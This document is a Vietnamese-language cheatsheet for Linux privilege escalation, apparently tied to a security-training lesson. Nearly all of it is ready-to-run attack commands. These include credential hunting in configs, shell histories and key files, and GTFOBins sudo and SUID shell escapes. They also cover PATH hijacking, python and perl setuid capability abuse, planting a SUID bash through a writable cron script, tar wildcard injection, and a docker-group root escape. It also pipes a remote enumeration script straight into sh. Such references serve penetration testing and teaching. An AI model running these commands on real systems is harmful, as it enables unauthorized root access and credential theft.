# Cheatsheet — Leo quyền Linux

> Tra nhanh. Chưa hiểu vì sao? → [bài học Leo quyền Linux](/linux-privesc/). Nguồn: [InternalAllTheThings](https://github.com/swisskyrepo/InternalAllTheThings/blob/main/docs/redteam/escalation/linux-privilege-escalation.md).

## Liệt kê nhanh

```bash
id; whoami; sudo -l                     # tôi là ai, chạy được gì bằng root
uname -a; cat /etc/os-release           # nhân, bản phân phối
find / -perm -4000 -type f 2>/dev/null  # file SUID
/usr/sbin/getcap -r / 2>/dev/null       # capabilities
cat /etc/crontab; ls -la /etc/cron.d/   # cron
find / -writable -type f 2>/dev/null | grep -vE '^/proc|^/sys'
```

Tự động:

```bash
curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

## Săn mật khẩu

```bash
grep -rniE 'pass(word|wd)?\s*[=:]' /etc /opt /var/www /home 2>/dev/null | head
cat ~/.bash_history /home/*/.bash_history 2>/dev/null
find / -name 'id_*' -o -name '*.pem' 2>/dev/null
env
```

## Sudo (GTFOBins)

```bash
sudo -l
# find:
sudo find . -exec /bin/sh \; -quit
# vim:  sudo vim -c ':!/bin/sh'
# less: sudo less /etc/profile  → gõ !/bin/sh
# awk:  sudo awk 'BEGIN{system("/bin/sh")}'
# env_keep LD_PRELOAD → nạp .so độc
```

## SUID / PATH hijack

```bash
# SUID binary trong GTFOBins:
/usr/bin/find . -exec /bin/sh -p \; -quit      # -p giữ quyền root
# PATH hijack (binary SUID gọi lệnh không đường dẫn tuyệt đối):
cd /tmp; printf '#!/bin/sh\n/bin/sh' > df; chmod +x df
export PATH=/tmp:$PATH; /path/to/suidbinary
```

## Capabilities

```bash
/usr/sbin/getcap -r / 2>/dev/null
# cap_setuid trên python:
./python -c 'import os; os.setuid(0); os.system("/bin/sh")'
# cap_setuid trên perl:
./perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/sh";'
```

## Cron

```bash
cat /etc/crontab; cat /etc/cron.d/*
ls -l /path/to/cron_script.sh          # kiểm tra quyền ghi
echo 'cp /bin/bash /tmp/rb; chmod 4755 /tmp/rb' >> /path/to/cron_script.sh
# chờ cron, rồi:
/tmp/rb -p
# wildcard injection (tar * trong script):
touch -- '--checkpoint=1'; touch -- '--checkpoint-action=exec=sh payload.sh'
```

## Nhóm & khác

```bash
# nhóm docker:
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# nhóm lxd/lxc, disk, adm... → tra GTFOBins / InternalAllTheThings
```
